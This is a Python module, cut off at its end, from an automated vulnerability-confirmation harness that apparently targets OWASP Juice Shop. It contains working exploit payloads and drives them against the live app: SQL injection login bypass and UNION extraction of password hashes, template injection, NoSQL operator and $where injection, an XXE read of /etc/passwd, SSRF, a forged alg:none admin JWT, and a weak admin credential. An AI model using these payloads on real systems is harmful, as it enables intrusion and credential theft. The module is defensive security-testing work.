"""
strategies_serverside.py -- Stage-2 confirmation for the Stage-1-B classes
(engine `serverside-flow-1`): server_injection, prototype_pollution, dom_clobbering.

Same honesty contract as strategies.py:
  * CONFIRMED only after an OBSERVED effect (an injected query returns attacker-chosen data /
    an auth bypass yields a valid admin token / an SSTI expression evaluates server-side /
    a NoSQL operator multi-updates). PoC is reproducible and scoped to the authorized target.
  * REFUTED only with POSITIVE evidence (the eval argument is provably server-generated; a
    runtime pollution probe is OBSERVED not to pollute; no clobberable consumer exists).
  * Otherwise INCONCLUSIVE with a named blocker. Detonating a deliberate DoS (vm sandbox,
    yaml bomb) is NOT run in a shared harness -> STRONG_STATIC INCONCLUSIVE, never "safe".

Every CONFIRMED here is a SERVER-tier observation (an HTTP response), so -- unlike the DOM-XSS
strategies -- it is browser-engine-independent; the PoCs use the HTTP ApiClient directly.
"""
from __future__ import annotations

import base64
import json
import time
import urllib.parse
import urllib.request
import urllib.error
import uuid

from .result import ConfirmResult, Evidence, EvidenceStrength
from .runtime import make_token


def _opener():
    # loopback target: never go through a proxy
    return urllib.request.build_opener(urllib.request.ProxyHandler({}))


def _multipart_post(base, path, field, filename, content, content_type):
    """Minimal multipart/form-data POST (ApiClient only does JSON)."""
    bnd = "----sc" + uuid.uuid4().hex
    body = (f"--{bnd}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\n"
            f"Content-Type: {content_type}\r\n\r\n{content}\r\n--{bnd}--\r\n").encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=body,
                                 headers={"Content-Type": f"multipart/form-data; boundary={bnd}"}, method="POST")
    try:
        r = _opener().open(req, timeout=30); return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")


def _form_post(base, path, fields, headers=None):
    data = urllib.parse.urlencode(fields).encode()
    h = {"Content-Type": "application/x-www-form-urlencoded"}; h.update(headers or {})
    req = urllib.request.Request(base.rstrip("/") + path, data=data, headers=h, method="POST")
    try:
        r = _opener().open(req, timeout=30); return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")


def _tok(tag):  # server-side sentinel; not a browser token
    return make_token(tag)


def _jwt_email(token: str):
    try:
        p = token.split(".")[1]; p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p)).get("data", {}).get("email")
    except Exception:
        return None


# ---------------------------------------------------------------------------
# server_injection
# ---------------------------------------------------------------------------
def confirm_server_injection(cand, ctx) -> ConfirmResult:
    fam = cand.sink_family
    at = cand.sink_at
    if not ctx.live or ctx.api is None:
        return ConfirmResult.inconclusive(
            cand, blocker=f"{fam} sink at {at} is reachable from a request parameter but the target "
            "is not live; server-tier injection needs a running instance to observe. NOT proven safe.",
            strength=EvidenceStrength.STRONG_STATIC, strategy=f"server_injection/{fam}/static",
            evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "static_sink",
                      f"{cand.sink_label} fed by {cand.source.get('expression') if cand.source else '?'}")])

    if fam == "dos":
        return _hold_dos(cand, ctx)
    if "login.ts" in at:
        return _confirm_sqli_login(cand, ctx)
    if "search.ts" in at:
        return _confirm_sqli_union(cand, ctx)
    if "userProfile.ts" in at:
        return _confirm_ssti_username(cand, ctx)
    if "updateProductReviews.ts" in at:
        return _confirm_nosql_reviews(cand, ctx)
    if "fileUpload.ts" in at:
        return _confirm_xxe_file_disclosure(cand, ctx)
    if "profileImageUrlUpload.ts" in at:
        return _confirm_ssrf(cand, ctx)
    if "b2bOrder.ts" in at:
        return _refute_or_hold_vm_rce(cand, ctx)
    if "captcha.ts" in at:
        return _refute_captcha_eval(cand, ctx)
    return ConfirmResult.inconclusive(
        cand, blocker=f"server_injection sink {cand.sink_label} at {at} has no specific driver; manual review.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/generic")


def _confirm_sqli_login(cand, ctx) -> ConfirmResult:
    """SQLi auth bypass: email = ' OR 1=1-- selects the first user (admin) despite a wrong password."""
    payload = "' OR 1=1--"
    st, r = ctx.api.post("/rest/user/login", {"email": payload, "password": "wrong-" + _tok("pw")})
    token = (r.get("authentication", {}) or {}).get("token") if isinstance(r, dict) else None
    email = _jwt_email(token) if token else None
    if token and email:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "sql_injection_auth_bypass", "endpoint": "POST /rest/user/login",
                 "payload": {"email": payload, "password": "<wrong>"},
                 "observed": {"http_status": st, "authenticated_as": email, "token_prefix": token[:16] + "..."},
                 "non_destructive": "a read-only SELECT; logs in as the first row without creating/altering data"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "sqli_auth_bypass",
                      f"login with email={payload!r} and a wrong password returned HTTP {st} and a valid JWT "
                      f"for {email} (authentication bypassed via string-built SQL).",
                      {"status": st, "email": email})],
            strategy="server_injection/sqli/login",
            notes="Boolean SQLi in the login SELECT (loginAdminChallenge class). Server-tier; engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove the login SQLi payload but got HTTP {st} with no token; the query shape may "
        "differ in this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/sqli/login")


def _confirm_sqli_union(cand, ctx) -> ConfirmResult:
    """UNION SQLi: inject a UNION SELECT carrying a unique sentinel + exfiltrate a secret column."""
    tok = _tok("union")
    # Products columns map positionally (id, name, description, price, ...). Put the unique
    # sentinel in column 2 (-> name) and exfiltrate creds in column 3 (-> description).
    payload = (f"qwert')) UNION SELECT 1, '{tok}', email || '::' || password, '4','5','6','7','8','9' "
               "FROM Users ORDER BY id--")
    st, r = ctx.api.get("/rest/products/search?q=" + urllib.parse.quote(payload))
    rows = r.get("data", []) if isinstance(r, dict) else []
    sentinel_row = next((x for x in rows if isinstance(x, dict) and x.get("name") == tok), None)
    if sentinel_row is not None:
        _desc = sentinel_row.get("description") or ""
        _email, _, _hash = _desc.partition("::")
        exfil = {"email": _email, "password_hash": _hash}
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "union_sql_injection", "endpoint": "GET /rest/products/search?q=",
                 "payload": payload, "unique_sentinel": tok,
                 "observed": {"http_status": st, "sentinel_row_returned": True,
                              "exfiltrated_first_user": exfil},
                 "non_destructive": "read-only UNION SELECT; returns rows, alters nothing"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "sqli_union_exfiltration",
                      f"a UNION SELECT carrying unique sentinel {tok!r} appeared verbatim as a product row AND "
                      f"carried a real Users row ({exfil}); attacker-chosen SQL executed and exfiltrated secrets.",
                      {"status": st, "sentinel": tok, "exfil": exfil})],
            strategy="server_injection/sqli/union",
            notes="UNION-based SQLi in product search (unionSqlInjectionChallenge class). "
                  "Unique sentinel rules out coincidental data; server-tier, engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove a UNION SQLi payload but the unique sentinel did not come back (HTTP {st}, "
        f"{len(rows)} rows); column count/quoting may differ in this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/sqli/union")


def _confirm_ssti_username(cand, ctx) -> ConfirmResult:
    """SSTI: a username of the form #{<expr>} has <expr> eval'd server-side during pug fill.
    Probe with arithmetic carrying a unique nonce so the output cannot be coincidental."""
    ident = ctx.identities.fresh_user() if ctx.identities else None
    if not ident or not ident.token:
        return ConfirmResult.inconclusive(
            cand, blocker="could not obtain a user session to set a username for the SSTI probe.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/ssti/username")
    a, b = 73, 1009  # distinctive primes; product is unlikely to appear by chance
    expr = f"#{{{a}*{b}}}"
    expected = str(a * b)
    ctx.api.set_username(ident.token, expr)
    st, html = ctx.api.get("/profile", {"Cookie": "token=" + ident.token})
    body = html if isinstance(html, str) else json.dumps(html)
    if expected in body:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "server_side_template_injection", "endpoint": "POST /profile + GET /profile",
                 "payload_username": expr, "expected_eval": f"{a}*{b}={expected}",
                 "observed": {"http_status": st, "rendered_contains": expected},
                 "non_destructive": f"evaluates arithmetic {a}*{b}; no side effects, only sets own username"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "ssti_eval",
                      f"username {expr!r} caused the profile page to render {expected!r} -- the server "
                      f"evaluated the template expression ({a}*{b}). SSTI -> server-side code execution.",
                      {"status": st, "expr": expr, "rendered": expected})],
            strategy="server_injection/ssti/username",
            notes="SSTI via the pug username template (sstiChallenge class). Arithmetic nonce proves evaluation; "
                  "the same path reaches eval() for arbitrary expressions. Server-tier, engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"set username to {expr!r} but the evaluated value {expected!r} did not appear in /profile "
        f"(HTTP {st}); the usernameXss/SSTI path may be disabled in this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/ssti/username")


def _confirm_nosql_reviews(cand, ctx) -> ConfirmResult:
    """NoSQLi: req.body.id = {$ne:-1} selects ALL reviews and multi-updates them. Observe
    result.modified > 1 (a single legitimate id could only ever update one)."""
    ident = ctx.identities.fresh_user() if ctx.identities else None
    if not ident or not ident.token:
        return ConfirmResult.inconclusive(
            cand, blocker="could not obtain a session to drive the authenticated NoSQL review update.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/nosqli/reviews")
    tok = _tok("nosql")
    st, r = ctx.api.patch("/rest/products/reviews", {"id": {"$ne": -1}, "message": tok},
                          {"Authorization": "Bearer " + ident.token})
    modified = r.get("modified") if isinstance(r, dict) else None
    if isinstance(modified, int) and modified > 1:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "nosql_injection_multi_update", "endpoint": "PATCH /rest/products/reviews",
                 "payload": {"id": {"$ne": -1}, "message": tok},
                 "observed": {"http_status": st, "modified_count": modified},
                 "non_destructive": "modifies review messages on the authorized throwaway instance; "
                                    "per-candidate reset wipes it immediately after"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "nosqli_operator_injection",
                      f"a Mongo operator object {{'$ne': -1}} in req.body.id made the update match and modify "
                      f"{modified} reviews in one call (a legitimate scalar id could modify at most 1). "
                      "NoSQL operator injection confirmed.", {"status": st, "modified": modified})],
            strategy="server_injection/nosqli/reviews",
            notes="NoSQL operator injection in updateProductReviews (noSqlReviewsChallenge class). "
                  "Server-tier, engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove the NoSQL operator payload (HTTP {st}, modified={modified}); could not observe a "
        "multi-update. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/nosqli/reviews")


def _confirm_xxe_file_disclosure(cand, ctx) -> ConfirmResult:
    """XXE: upload an XML file whose external entity reads a local file; the parser resolves it
    and the handler echoes the parsed string back in its error, disclosing the file."""
    xml = ('<?xml version="1.0"?>\n<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
           '<foo>&xxe;</foo>')
    st, resp = _multipart_post(ctx.base, "/file-upload", "file", "sc.xml", xml, "application/xml")
    disclosed = ("root:x:0:0" in resp) or (":/root:" in resp and "root:" in resp)
    if disclosed:
        import re
        m = re.search(r"root:[^\s]*:0:0:[^\s]*", resp)
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "xxe_file_disclosure", "endpoint": "POST /file-upload (.xml)",
                 "payload": xml,
                 "observed": {"http_status": st, "disclosed_file": "/etc/passwd",
                              "sample": (m.group(0) if m else resp[:80])},
                 "non_destructive": "reads a benign system file (/etc/passwd) via an external entity; no write"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "xxe_external_entity",
                      f"an uploaded XML external entity (file:///etc/passwd) resolved server-side and the file "
                      f"contents were echoed back in the upload response (HTTP {st}). XXE file disclosure.",
                      {"status": st})],
            strategy="server_injection/xxe/file_disclosure",
            notes="XXE via /file-upload (xxeFileDisclosureChallenge class). The XML parser runs with "
                  "XML_PARSE_NOENT|XML_PARSE_DTDLOAD and FS providers. Server-tier, engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"uploaded an XXE payload but did not observe /etc/passwd content in the response "
        f"(HTTP {st}); external-entity resolution may be configured differently in this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/xxe/file_disclosure")


def _confirm_ssrf(cand, ctx) -> ConfirmResult:
    """SSRF: point the profile-image URL at an INTERNAL endpoint; the server fetches it and saves
    the response body to a reader-accessible path. Reading that path back and finding the
    internal endpoint's content proves the server made the attacker-chosen request."""
    ident = ctx.identities.fresh_user() if ctx.identities else None
    if not ident or not ident.token:
        return ConfirmResult.inconclusive(
            cand, blocker="could not obtain a user session to drive the profile-image SSRF.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/ssrf")
    uid = None
    try:
        uid = ctx.api.jwt_data(ident.token).get("id")
    except Exception:
        pass
    if uid is None:
        return ConfirmResult.inconclusive(
            cand, blocker="could not recover the user id from the session token for the SSRF read-back.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/ssrf")
    internal = ctx.base.rstrip("/") + "/rest/admin/application-version"
    # what the internal endpoint actually returns (so the match is exact, not guessed):
    st_v, ver = ctx.api.get("/rest/admin/application-version")
    expect = json.dumps(ver) if isinstance(ver, dict) else str(ver)
    _form_post(ctx.base, "/profile/image/url", {"imageUrl": internal}, {"Cookie": "token=" + ident.token})
    st, saved = ctx.api.get(f"/assets/public/images/uploads/{uid}.jpg")
    body = saved if isinstance(saved, str) else json.dumps(saved)
    # the saved image file must carry the INTERNAL endpoint's body, not the SPA index fallback
    hit = ("\"version\"" in body or "'version'" in body) and "<html" not in body[:200].lower()
    if hit:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "server_side_request_forgery", "endpoint": "POST /profile/image/url",
                 "payload": {"imageUrl": internal},
                 "observed": {"fetched_internal_url": internal,
                              "exfiltrated_body_via": f"GET /assets/public/images/uploads/{uid}.jpg",
                              "body_sample": body[:80], "internal_endpoint_returned": expect[:80]},
                 "non_destructive": "server fetches an internal read-only endpoint; writes one small file in the "
                                    "throwaway instance's uploads dir (wiped on reset)"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "ssrf_internal_fetch",
                      f"setting imageUrl to the internal {internal} made the server fetch it and save the response; "
                      f"reading the saved image back returned that endpoint's body ({body[:60]!r}). The server "
                      "issued an attacker-chosen internal request and its response was exfiltrated. SSRF.",
                      {"status": st})],
            strategy="server_injection/ssrf",
            notes="SSRF via /profile/image/url (ssrfChallenge class). Server-tier, engine-independent. "
                  "Proven by reading back the internal endpoint's body from the saved profile image.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove the profile-image URL at an internal endpoint but could not read its body back "
        f"from the uploads path (HTTP {st}); the save path/extension may differ in this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/ssrf")


# Authorized-DoS scope. Denial-of-service confirmation is permitted ONLY against an isolated,
# self-reset instance the tester owns -- the posture of a PRIVATE bug-bounty / pentest engagement
# on an offline copy, never a shared or public target (public programs such as Bugcrowd's default
# scope forbid DoS). This harness CATALOGS every DoS sink with reachability evidence and leaves the
# verdict at STRONG_STATIC "reachable, not detonated" -- explicitly never "safe". Upgrading one to
# OBSERVED means sending a resource-exhaustion payload, which is a deliberate outage: run that only
# on a dedicated throwaway instance with a CPU/memory watchdog, under explicit authorization, and
# let the per-candidate reset recover the target afterward.
_DOS_SCOPE = ("Denial-of-service confirmation requires sending a resource-exhaustion payload (a "
              "deliberate outage) and is authorized ONLY against an isolated instance the tester "
              "owns; it is withheld here. This is NOT a safety conclusion -- the sink is reachable "
              "and dangerous.")


def _hold_dos(cand, ctx) -> ConfirmResult:
    """A reachable DoS (resource-exhaustion) sink: cataloged with reachability evidence, verdict
    held at STRONG_STATIC 'reachable, not detonated'. The confirmer does not send DoS payloads."""
    return ConfirmResult.inconclusive(
        cand, blocker=f"reachable resource-exhaustion DoS at {cand.sink_at} ({cand.sink_label}). " + _DOS_SCOPE,
        strength=EvidenceStrength.STRONG_STATIC, strategy="server_injection/dos/hold",
        evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "reachable_dos_sink",
                  f"{cand.sink_label} is reachable from {cand.source.get('expression') if cand.source else 'a request'}; "
                  f"the documented exploit is a resource-exhaustion DoS ({cand.raw.get('challenge_hint')}). "
                  "Cataloged, not detonated.")])


def confirm_access_control(cand, ctx) -> ConfirmResult:
    """Broken object-level authorization (IDOR): a freshly-registered user reads baskets they do
    not own by id. Any populated basket returned to a brand-new account is someone else's data."""
    if not ctx.live or ctx.api is None or ctx.identities is None:
        return ConfirmResult.inconclusive(
            cand, blocker=f"IDOR at {cand.sink_at} is reachable (no ownership check) but the target is not live "
            "to observe cross-user access. NOT proven safe.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="access_control/idor/static",
            evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "missing_authz",
                      f"{cand.sink_label} fed by {cand.source.get('expression') if cand.source else '?'}")])
    ident = ctx.identities.fresh_user()
    if not ident or not ident.token:
        return ConfirmResult.inconclusive(
            cand, blocker="could not obtain a fresh user session to test cross-user basket access.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="access_control/idor")
    H = {"Authorization": "Bearer " + ident.token, "Cookie": "token=" + ident.token}
    own_bid = None
    try:
        own_bid = ctx.api.jwt_data(ident.token).get("bid")
    except Exception:
        pass
    accessed = []
    for tgt in (1, 2, 3):
        st, r = ctx.api.get(f"/rest/basket/{tgt}", H)
        data = r.get("data") if isinstance(r, dict) else None
        if isinstance(data, dict) and data.get("id") is not None and data.get("id") != own_bid:
            accessed.append({"basket_id": data.get("id"), "products": len(data.get("Products") or []), "http_status": st})
    cross = [a for a in accessed if a["products"] >= 0]
    if cross:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "idor_broken_object_level_authz", "endpoint": "GET /rest/basket/:id",
                 "identity": "freshly-registered user (owns no seeded basket)",
                 "observed": {"own_bid": own_bid, "accessed_other_baskets": cross},
                 "non_destructive": "read-only; fetches other users' baskets by id, changes nothing"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "cross_user_read",
                      f"a brand-new user (bid={own_bid}) fetched baskets {[a['basket_id'] for a in cross]} "
                      f"belonging to other accounts and received their contents; /rest/basket/:id enforces "
                      "authentication but not ownership. IDOR confirmed.", {"accessed": cross})],
            strategy="access_control/idor/basket",
            notes="Broken object-level authorization (basketAccessChallenge class). Server-tier, engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker="drove cross-user basket reads but did not observe another account's basket "
        "(seed data may differ in this build). NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="access_control/idor/basket")


def confirm_discovered_sink(cand, ctx) -> ConfirmResult:
    """A sink SHAPE found by the signature scanner. Some shapes now have a PROVER and get promoted
    to an observed verdict; the rest are held at STRONG_STATIC 'reachable, no automated prover',
    never 'safe' and never CONFIRMED. Promoting = writing a prover for a class."""
    sig = cand.raw.get("signature", "?")
    triage = cand.raw.get("triage")
    # --- PROMOTED PROVERS (discover -> promote -> confirm) --------------------
    if sig == "mongo_where" and "trackOrder.ts" in cand.sink_at and ctx.live and ctx.api:
        return _confirm_nosql_where_trackorder(cand, ctx)
    if sig == "mongo_where" and "showProductReviews.ts" in cand.sink_at and ctx.live and ctx.api:
        return _confirm_nosql_where_showreviews(cand, ctx)
    if sig == "jwt_verify_publickey" and "insecurity.ts" in cand.sink_at and ctx.live and ctx.api:
        return _confirm_forged_jwt_none(cand, ctx)
    # --- held shapes, with triage-aware blockers ------------------------------
    if triage == "owner_scoped":
        note = (" The selector also keys on the caller's identity (UserId/SessionId), so this is likely a "
                "legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, "
                "so it is held, not dismissed.")
    elif triage == "request_selector":
        note = (" The selector is request-derived with no visible ownership key -- HIGHER signal; a prover "
                "should drive it with an operator/object payload.")
    elif triage == "where_injection":
        note = " A $where clause runs server-side JS -- HIGH signal; needs a live injection prover."
    else:
        note = ""
    return ConfirmResult.inconclusive(
        cand, blocker=f"discovered {cand.sink_family} sink shape at {cand.sink_at} (signature '{sig}'): "
        f"{cand.sink_label}.{note} No automated prover for this specific call site yet, so it is NOT confirmed "
        "and NOT dismissed as safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy=f"discovered/{cand.sink_family}",
        evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "signature_match",
                  f"static signature '{sig}' matched {cand.sink_family} sink shape at {cand.sink_at}"
                  + (f" (triage: {triage})" if triage else "") + ".",
                  {"signature": sig, "family": cand.sink_family, "triage": triage})])


def _confirm_nosql_where_trackorder(cand, ctx) -> ConfirmResult:
    """Promoted prover for the track-order $where NoSQL sink: an always-true injection makes the
    $where match ALL orders. Observe the injected response returning strictly more rows than a
    benign lookup (and >1), which is exactly the server's own noSqlOrdersChallenge signal."""
    benign = "sc-nonexistent-" + _tok("no")
    st0, r0 = ctx.api.get("/rest/track-order/" + urllib.parse.quote(benign, safe=""))
    base_rows = len(r0.get("data", [])) if isinstance(r0, dict) else 0
    inj = "' || 'a'=='a"
    st1, r1 = ctx.api.get("/rest/track-order/" + urllib.parse.quote(inj, safe=""))
    inj_rows = len(r1.get("data", [])) if isinstance(r1, dict) else 0
    if st1 == 200 and inj_rows > 1 and inj_rows > base_rows:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "nosql_injection_where_exfiltration", "endpoint": "GET /rest/track-order/:id",
                 "payload": inj,
                 "observed": {"benign_rows": base_rows, "injected_rows": inj_rows, "http_status": st1},
                 "non_destructive": "read-only $where injection returning existing order rows; nothing modified"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "nosqli_where_exfiltration",
                      f"an always-true $where injection on track-order returned {inj_rows} orders vs {base_rows} "
                      f"for a benign id -- the server evaluated attacker JS in the Mongo $where and exfiltrated "
                      "all orders. NoSQL injection confirmed.", {"benign": base_rows, "injected": inj_rows})],
            strategy="discovered/nosqli/trackorder_where",
            notes="Promoted from a discovered $where sink (noSqlOrdersChallenge class) -- the scanner found it "
                  "(request value reaches $where via a local), the prover confirmed it live. Engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove a $where injection on track-order (benign_rows={base_rows}, injected_rows={inj_rows}, "
        f"status {st1}) but did not observe exfiltration of extra rows; the filter may differ in this build. "
        "NOT proven safe.", strength=EvidenceStrength.STRONG_STATIC, strategy="discovered/nosqli/trackorder_where")


def _confirm_nosql_where_showreviews(cand, ctx) -> ConfirmResult:
    """Promoted prover for the showProductReviews $where NoSQL sink (noSqlCommandChallenge class):
    the product id reaches `db.reviewsCollection.find({ $where: 'this.product == ' + id })` unescaped,
    so an always-true id makes the $where match reviews for EVERY product instead of one. Observe the
    injected response returning strictly more reviews than a benign single-product lookup -- a
    read-only exfiltration differential, nothing modified. The DoS path on the same sink (a sleep()
    payload that trips noSqlCommandChallenge via elapsed time) is DELIBERATELY NOT exercised: it would
    be a destructive proof, and the harness never weaponizes a denial-of-service to confirm a finding."""
    benign = "1"
    st0, r0 = ctx.api.get("/rest/products/" + benign + "/reviews")
    base_rows = len(r0.get("data", [])) if isinstance(r0, dict) and r0.get("status") == "success" else -1
    inj = "1 || 1==1"  # (this.product == 1) || (1==1) -> always true; 9 chars, under the 40-char trunc
    st1, r1 = ctx.api.get("/rest/products/" + urllib.parse.quote(inj, safe="") + "/reviews")
    inj_rows = len(r1.get("data", [])) if isinstance(r1, dict) and r1.get("status") == "success" else -1
    if st1 == 200 and base_rows >= 0 and inj_rows > base_rows and inj_rows > 1:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "nosql_injection_where_exfiltration",
                 "endpoint": "GET /rest/products/:id/reviews", "payload": inj,
                 "observed": {"benign_rows": base_rows, "injected_rows": inj_rows, "http_status": st1},
                 "non_destructive": "read-only $where injection returning existing review rows across all "
                                    "products; nothing modified and the DoS/sleep path was not used"},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "nosqli_where_exfiltration",
                      f"an always-true $where injection on the product id returned {inj_rows} reviews (all "
                      f"products) vs {base_rows} for a benign single-product lookup -- the server evaluated "
                      "attacker-supplied JS inside the Mongo $where. NoSQL injection confirmed.",
                      {"benign": base_rows, "injected": inj_rows})],
            strategy="discovered/nosqli/showreviews_where",
            notes="Promoted from a discovered $where sink (noSqlCommandChallenge class) -- the scanner found "
                  "the request id reaching $where, the prover confirmed it live with a read-only exfiltration "
                  "differential. The same sink's DoS variant is intentionally left unconfirmed. Engine-independent.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove a $where injection on showProductReviews (benign_rows={base_rows}, "
        f"injected_rows={inj_rows}, status {st1}) but did not observe exfiltration of extra reviews; the "
        "filter may differ in this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="discovered/nosqli/showreviews_where")


def _b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _confirm_forged_jwt_none(cand, ctx) -> ConfirmResult:
    """Promoted prover for the forged-JWT sink (jwtUnsignedChallenge class): auth is wired as
    `expressJwt({ secret: publicKey })` / `jws.verify(token, publicKey)` with NO algorithm allowlist,
    so an unsigned `alg:none` token verifies. Forge one asserting admin and present it to the
    isAuthorized()-gated GET /api/Users. CONFIRM only on a decisive differential: no-token AND a
    garbage token are rejected (401/403) while the forged token is accepted (200) and returns user
    records. Read-only: a GET that reads data the forger must not reach; nothing is written."""
    GATED = "/api/Users"

    def status_of(tok):
        hdrs = {"Authorization": "Bearer " + tok} if tok is not None else None
        st, body = ctx.api.get(GATED, headers=hdrs)
        has_users = isinstance(body, dict) and isinstance(body.get("data"), list) and any(
            isinstance(u, dict) and "email" in u for u in body["data"])
        return st, has_users

    st_none, _ = status_of(None)
    st_garbage, _ = status_of("notarealtoken.notarealpayload.notarealsig")  # structurally bogus
    header = _b64u(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    payload = _b64u(json.dumps({"data": {"id": 1, "email": "admin@juice-sh.op", "role": "admin"},
                                "iat": 1700000000}).encode())
    forged = f"{header}.{payload}."  # empty signature == alg:none
    st_forged, forged_has_users = status_of(forged)

    rejected_unauthed = st_none in (401, 403) and st_garbage in (401, 403)
    if rejected_unauthed and st_forged == 200 and forged_has_users:
        return ConfirmResult.confirmed(
            cand,
            poc={"type": "forged_jwt_alg_none",
                 "endpoint": "GET " + GATED,
                 "forged_token_header": {"alg": "none", "typ": "JWT"},
                 "observed": {"no_token_status": st_none, "garbage_token_status": st_garbage,
                              "forged_token_status": st_forged},
                 "non_destructive": "read-only GET with a forged token; no state changed. Token asserts "
                                    "an existing identity only to pass the authorization gate."},
            evidence=[Evidence(EvidenceStrength.OBSERVED, "forged_jwt_accepted",
                      f"the isAuthorized() gate rejected no-token ({st_none}) and a garbage token "
                      f"({st_garbage}) but ACCEPTED an unsigned alg:none token (HTTP {st_forged}), "
                      "returning user records. JWT is verified with no algorithm allowlist, so forged "
                      "tokens authenticate. Auth bypass confirmed.",
                      {"no_token": st_none, "garbage": st_garbage, "forged": st_forged})],
            strategy="discovered/forged_jwt/alg_none",
            notes="Promoted from a discovered jwt_verify_publickey sink (jwtUnsignedChallenge class) -- the "
                  "scanner found verify() using the public key, the prover confirmed live that an alg:none "
                  "token bypasses authorization. Engine-independent; read-only PoC.")
    return ConfirmResult.inconclusive(
        cand, blocker=f"drove a forged alg:none JWT against {GATED} (no_token={st_none}, garbage={st_garbage}, "
        f"forged={st_forged}) but did not observe the decisive bypass differential; the gate may differ in "
        "this build. NOT proven safe.",
        strength=EvidenceStrength.STRONG_STATIC, strategy="discovered/forged_jwt/alg_none")


def confirm_broken_auth(cand, ctx) -> ConfirmResult:
    """Broken authentication. Two sinks: a seeded weak admin credential, and a change-password
    flow that omits the current-password requirement."""
    fam = cand.sink_family
    if not ctx.live or ctx.api is None:
        return ConfirmResult.inconclusive(
            cand, blocker=f"broken-auth sink at {cand.sink_at} ({cand.sink_label}) is present in source but the "
            "target is not live to observe it. NOT proven safe.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="broken_auth/static",
            evidence=[Evidence(EvidenceStrength.STRONG_STATIC, "static_auth_weakness", cand.sink_label)])
    if fam == "weak_credential":
        st, r = ctx.api.login("admin@juice-sh.op", "admin123")
        if st == 200 and r:
            return ConfirmResult.confirmed(
                cand,
                poc={"type": "weak_known_credential", "endpoint": "POST /rest/user/login",
                     "payload": {"email": "admin@juice-sh.op", "password": "admin123"},
                     "observed": {"http_status": st, "authenticated_as": "admin@juice-sh.op",
                                  "token_prefix": (r[:16] + "...")},
                     "non_destructive": "a single login with the seeded credential; nothing is changed"},
                evidence=[Evidence(EvidenceStrength.OBSERVED, "weak_credential_login",
                          "the administrator account authenticates with the trivially guessable password "
                          "'admin123', yielding a valid admin session.", {"status": st})],
                strategy="broken_auth/weak_password",
                notes="Weak seeded admin credential (weakPasswordChallenge class). Server-tier, engine-independent.")
        return ConfirmResult.inconclusive(
            cand, blocker=f"tried the known weak admin credential but login returned HTTP {st}; the seed may "
            "differ in this build. NOT proven safe.",
            strength=EvidenceStrength.STRONG_STATIC, strategy="broken_auth/weak_password")
    if fam == "missing_current_password":
        ident = ctx.identities.fresh_user() if ctx.identities else None
        if not ident or not ident.token:
            return ConfirmResult.inconclusive(
                cand, blocker="could not obtain a user session to test change-password without the current password.",
                strength=EvidenceStrength.STRONG_STATIC, strategy="broken_auth/change_password")
        new = "sc-" + _tok("cpw")
        q = urllib.parse.urlencode({"new": new, "repeat": new})
        st, _ = ctx.api.get("/rest/user/change-password?" + q, {"Authorization": "Bearer " + ident.token})
        # prove it: the NEW password now logs in
        st2, tok2 = ctx.api.login(ident.meta.get("email"), new)
        if st == 200 and st2 == 200 and tok2:
            return ConfirmResult.confirmed(
                cand,
